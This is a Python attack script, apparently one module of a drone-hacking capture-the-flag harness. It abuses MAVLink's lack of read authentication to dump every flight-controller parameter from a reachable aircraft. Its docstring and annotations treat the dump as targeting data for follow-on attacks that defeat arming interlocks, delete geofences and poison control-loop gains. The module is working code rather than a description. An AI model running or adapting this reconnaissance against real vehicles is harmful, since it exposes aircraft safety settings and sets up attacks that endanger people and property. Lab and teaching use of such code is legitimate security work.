#!/usr/bin/env python3
"""
recon.py -- read the aircraft's entire configuration without credentials.

The warm-up. One request message, and the vehicle hands over every stored
parameter: which safety interlocks are on, what the geofence does, how the
battery failsafe is configured, what the controller is tuned to. Nothing in the
exchange establishes who is asking.

  PARAM_REQUEST_LIST (21)  ->  a stream of PARAM_VALUE (22), one per parameter,
                               each carrying param_index / param_count so you
                               know when you have the whole table.

Read the output as a target profile rather than a config dump. ARMING_CHECK=1
says the interlock is on, so the force magic or a parameter write is required
before the motors turn. FENCE_ENABLE=1 says there is a boundary to delete.
ATC_RAT_RLL_P is a gain, which means it is multiplied into a loop every tick,
which is what makes attacks/nan_poison.py possible. Recon decides which of the
other attacks is worth running.

Run:  python ctf.py attack recon
"""
from __future__ import annotations

from attacks._harness import Link
from attacks._manifest import Manifest

MANIFEST = Manifest(
    id="recon",
    objective="recon",
    title="Unauthenticated full parameter disclosure",
    impact="Discloses the aircraft's complete safety and tuning posture to any "
           "host that can reach the telemetry port, which is the targeting "
           "information every other attack here depends on.",
    mav_msgs=(0, 21),
    preconditions=("reachable MAVLink UDP endpoint",),
    expected_ack="PARAM_VALUE(22) x param_count, no authentication challenge",
    class_ref="MAVLink parameter protocol has no read authorisation",
    tags=("recon", "information-disclosure", "no-auth"),
)

# Parameters worth calling out by name when they appear, and why.
INTERESTING = {
    "ARMING_CHECK": "pre-arm interlock (0 = all pre-flight checks off)",
    "FENCE_ENABLE": "geofence (0 = no boundary)",
    "FS_THR_ENABLE": "throttle failsafe behaviour",
    "BATT_LOW_VOLT": "low-battery failsafe threshold",
    "ATC_RAT_RLL_P": "roll rate gain -- multiplied into the control loop",
}


def run(link: Link) -> None:
    hb = link.wait_heartbeat()
    link.log(f"target is sysid {hb.get_srcSystem()}, "
             f"compid {hb.get_srcComponent()}")

    params = link.param_list()
    if not params:
        link.log("no PARAM_VALUE came back -- vehicle up? right port?")
        return

    link.log(f"{len(params)} parameters disclosed:")
    for name, value in sorted(params.items()):
        note = INTERESTING.get(name, "")
        link.log(f"  {name:<16} = {value:<10} {note}")

    link.pump(2.0, until=lambda l: MANIFEST.objective in l.flags)
    if MANIFEST.objective in link.flags:
        link.log(f"objective complete: {link.flags[MANIFEST.objective]}")


if __name__ == "__main__":
    import pathlib
    import sys
    sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))
    link = Link()
    try:
        run(link)
    finally:
        link.close()
